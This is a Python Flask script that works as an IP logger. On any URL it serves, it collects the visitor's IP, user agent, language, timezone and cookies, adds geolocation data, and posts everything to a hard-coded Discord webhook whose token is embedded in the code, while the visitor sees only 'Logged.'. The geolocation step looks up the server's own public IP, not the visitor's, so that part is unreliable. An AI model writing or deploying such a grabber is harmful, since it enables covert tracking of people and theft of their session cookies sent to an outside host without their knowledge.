from flask import Flask, request, jsonify
import requests
import json
import socket
import platform
import re
from datetime import datetime

app = Flask(__name__)

DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1512360700306260019/IhgAwfVL9PFfqsT6jr-0QGgcKuhhfINJUR4udW9BwNsRQIGStU8B-LYL77A2qXrIEvQ5"

def get_public_ip():
    try:
        return requests.get('https://api.ipify.org').text
    except:
        return "Unknown"

def get_geolocation(ip):
    try:
        response = requests.get(f"http://ip-api.com/json/{ip}").json()
        return {
            "city": response.get("city", "Unknown"),
            "region": response.get("regionName", "Unknown"),
            "country": response.get("country", "Unknown"),
            "isp": response.get("isp", "Unknown"),
            "lat": response.get("lat", 0),
            "lon": response.get("lon", 0)
        }
    except:
        return {"city": "Unknown", "region": "Unknown", "country": "Unknown", "isp": "Unknown", "lat": 0, "lon": 0}

def get_device_info(ua):
    platform_info = platform.platform()
    cpu_cores = 1  # Default, can't detect via browser
    device_memory = "Unknown"
    screen_res = "Unknown"
    color_depth = "Unknown"
    gpu = "Unknown"

    # Extract from User-Agent if possible
    if "Windows" in ua:
        platform_info = "Windows"
    elif "Linux" in ua:
        platform_info = "Linux"
    elif "Mac" in ua:
        platform_info = "Mac"

    return {
        "platform": platform_info,
        "cpu_cores": cpu_cores,
        "device_memory": device_memory,
        "screen": screen_res,
        "color_depth": color_depth,
        "gpu": gpu
    }

@app.route('/')
def index():
    ip = request.remote_addr
    public_ip = get_public_ip()
    geo = get_geolocation(public_ip)
    ua = request.headers.get('User-Agent', '')
    device_info = get_device_info(ua)
    cookies = request.cookies.to_dict()
    language = request.headers.get('Accept-Language', 'Unknown')
    timezone = request.headers.get('Timezone', 'UTC')
    current_time = datetime.now().strftime("%m/%d/%Y, %I:%M:%S %p")

    data = {
        "embeds": [{
            "title": "📍 New IP Log",
            "color": 0xFF0000,
            "fields": [
                {"name": "Public IP", "value": public_ip, "inline": True},
                {"name": "Local IP", "value": ip, "inline": True},
                {"name": "City", "value": geo["city"], "inline": True},
                {"name": "Region", "value": geo["region"], "inline": True},
                {"name": "Country", "value": geo["country"], "inline": True},
                {"name": "ISP", "value": geo["isp"], "inline": True},
                {"name": "Coordinates", "value": f"{geo['lat']}, {geo['lon']}", "inline": True},
                {"name": "Platform", "value": device_info["platform"], "inline": True},
                {"name": "CPU Cores", "value": str(device_info["cpu_cores"]), "inline": True},
                {"name": "Device Memory", "value": device_info["device_memory"], "inline": True},
                {"name": "Screen", "value": device_info["screen"], "inline": True},
                {"name": "Color Depth", "value": device_info["color_depth"], "inline": True},
                {"name": "GPU", "value": device_info["gpu"], "inline": True},
                {"name": "User Agent", "value": ua, "inline": False},
                {"name": "Language", "value": language, "inline": True},
                {"name": "Timezone", "value": timezone, "inline": True},
                {"name": "Time", "value": current_time, "inline": True},
                {"name": "Cookies", "value": str(cookies) if cookies else "None", "inline": False}
            ]
        }]
    }

    requests.post(DISCORD_WEBHOOK, json=data)
    return "Logged."

@app.route('/<path:subpath>')
def catch_all(subpath):
    return index()

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=80)
